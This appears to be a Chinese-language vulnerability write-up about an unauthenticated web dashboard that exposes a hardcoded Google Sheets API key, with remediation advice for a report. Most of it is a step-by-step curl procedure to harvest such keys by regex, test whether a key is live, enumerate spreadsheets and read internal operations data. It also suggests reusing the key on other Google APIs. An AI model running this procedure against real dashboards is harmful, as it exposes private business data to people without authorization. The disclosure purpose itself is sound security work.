# 公网无鉴权运营看板硬编码有效 Google Sheets API Key（匿名可读内部运营数据表）

## 指纹与发现面
- 目标形态：Hostinger 等共享主机上用 nginx 直接挂一个纯前端「运营看板」单页（本例 127KB HTML，Server: nginx/1.24.0 (Ubuntu)），无任何登录/鉴权。
- 特征：`curl -s http://<IP>:<PORT>/ | grep -o "AIzaSy[A-Za-z0-9_-]\{10,\}"` —— Google API key（AIza 开头 39 字符）直接内嵌在 `const API_KEY='...'` 之类的前端常量里。

## 复现步骤
1) 确认看板公网无鉴权可达：
   curl -s -D- "http://<IP>:<PORT>/" -o board.html
   判据：HTTP 200、大体积 text/html、源码内含 `API_KEY='AIzaSy...'`。
2) 验活 key（关键判别：404 vs 403）：
   curl -s "https://sheets.googleapis.com/v4/spreadsheets/1FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE?key=<KEY>&fields=sheets.properties"
   - 404 {"code":404,"status":"NOT_FOUND"} = key 认证通过、只是表不存在 → key 有效
   - 403 "API key not valid" = key 已失效
   - 403 "RefererNotAllowedError" / "IP referer restriction" = key 加了来源限制，匿名直打失败（可试从看板同源发 XHR 复现 Referer）
3) 枚举表元数据（key 通常配多张表，从看板源码 grep 出 spreadsheetId：`[a-zA-Z0-9_-]{44}` 模式）：
   curl -s "https://sheets.googleapis.com/v4/spreadsheets/<ID>?key=<KEY>&fields=properties.title,sheets.properties.title"
4) 读任意工作表 values：
   curl -s "https://sheets.googleapis.com/v4/spreadsheets/<ID>/values/<工作表名URL编码>!A1:D10?key=<KEY>"

## 判据（成立条件）
- key 对 404 假 ID 返回 404 NOT_FOUND（而非 403 invalid）→ 认证通过；
- 对真实运营表返回 200 且含表名/工作表清单；
- values 端点返回真实业务数据行（日期/日活/渠道数值）→ 匿名可读成立。

## 已验证的横向影响示例
同一 key 至少可读 3 张真实运营表：渠道监控表（留存率/重点渠道/总注册）、每日数据报表（每日数据登记/数据源/留存）、投放数据表（各产品月总/cpa 每日明细）；values 实测读到日活业务数据行。另可测试 key 是否受 API restrictions 限制——若未限制，可横向打 Geocoding/Translate/Drive 等其它 Google API（视 key 的 API 限制而定）。

## 失败常见原因
- 403 API key not valid：key 已被 Google 撤销。
- 403 来自 API restrictions / referrer 限制：看板同源发请求可带正确 Referer，但匿名第三方直打不行——本链失效。
- 看板下线或改了鉴权：步骤 1 不再返回 200。
- key 仅限 Sheets API：横向影响限于 Sheets 数据面，无服务器控制权（定级 high 而非 critical 的原因）。

## 修复建议（供报告）
撤销/轮换该 key；看板加鉴权或下线；Google Cloud Console 对 key 加 HTTP referrer 限制 + API 限制；运营数据表改服务端代理读取。